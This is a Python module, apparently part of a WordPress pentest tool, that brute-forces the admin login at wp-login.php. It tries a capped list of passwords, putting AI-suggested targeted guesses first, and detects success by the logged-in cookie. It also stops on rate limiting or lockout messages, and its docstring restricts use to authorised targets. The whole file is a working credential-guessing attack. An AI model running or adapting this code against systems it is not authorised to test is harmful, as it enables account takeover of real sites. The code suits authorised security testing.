"""Capped, authorised-only password brute-force against the identified admin.

Primary method is the normal login form (one request per attempt, success detected
by the ``wordpress_logged_in`` cookie). It is lockout-aware: on a 429 or a lockout
message it stops immediately so it never locks out the account it is testing.

Ethics: only ever run against a target you own or are authorised to test. The
built-in list is tiny (a demo, not a real cracking run); extend it with --passwords.
"""

from __future__ import annotations

import time
from importlib import resources

from .http_client import HttpError, WpHttp
from .models import BruteforceResult, Report

_LOCKOUT = ("too many failed login", "locked out")


def load_common_passwords() -> list[str]:
    try:
        text = resources.files("wp_enum_agent.data").joinpath("common_passwords.txt").read_text()
    except (FileNotFoundError, ModuleNotFoundError):
        return ["admin", "password", "123456"]
    out = []
    for line in text.splitlines():
        line = line.strip()
        if line and not line.startswith("#") and line not in out:
            out.append(line)
    return out


def build_password_list(extra: list[str], suggested: list[str], cap: int) -> list[str]:
    """Order: AI-suggested (targeted) first, then user extras, then the common list."""
    ordered: list[str] = []
    for group in (suggested, extra, load_common_passwords()):
        for pw in group:
            if pw and pw not in ordered:
                ordered.append(pw)
    return ordered[:cap]


def _login_succeeded(http: WpHttp) -> bool:
    return any(c.name.startswith("wordpress_logged_in") for c in http.session.cookies)


def bruteforce_login(
    http: WpHttp,
    report: Report,
    username: str,
    passwords: list[str],
    *,
    delay: float = 0.3,
) -> BruteforceResult:
    result = BruteforceResult(attempted=True, username=username)
    http.prime_login_cookie()

    for pw in passwords:
        result.attempts += 1
        try:
            resp = http.post(
                "wp-login.php",
                data={
                    "log": username,
                    "pwd": pw,
                    "wp-submit": "Log In",
                    "testcookie": "1",
                    "redirect_to": "",
                },
            )
        except HttpError as exc:
            report.note(f"bruteforce: request failed: {exc}")
            result.stopped_reason = "network error"
            break

        if _login_succeeded(http):
            result.found = True
            result.password = pw
            report.note(f"bruteforce: valid credentials found for '{username}'")
            break

        if resp.status_code == 429:
            result.stopped_reason = "rate-limited (429)"
            report.note("bruteforce: rate-limited — stopping to avoid lockout")
            break
        if any(s in (resp.text or "").lower() for s in _LOCKOUT):
            result.stopped_reason = "lockout detected"
            report.note("bruteforce: lockout detected — stopping")
            break
        time.sleep(delay)

    if not result.found and not result.stopped_reason:
        report.note(
            f"bruteforce: no weak password found for '{username}' in {result.attempts} tries"
        )
    return result
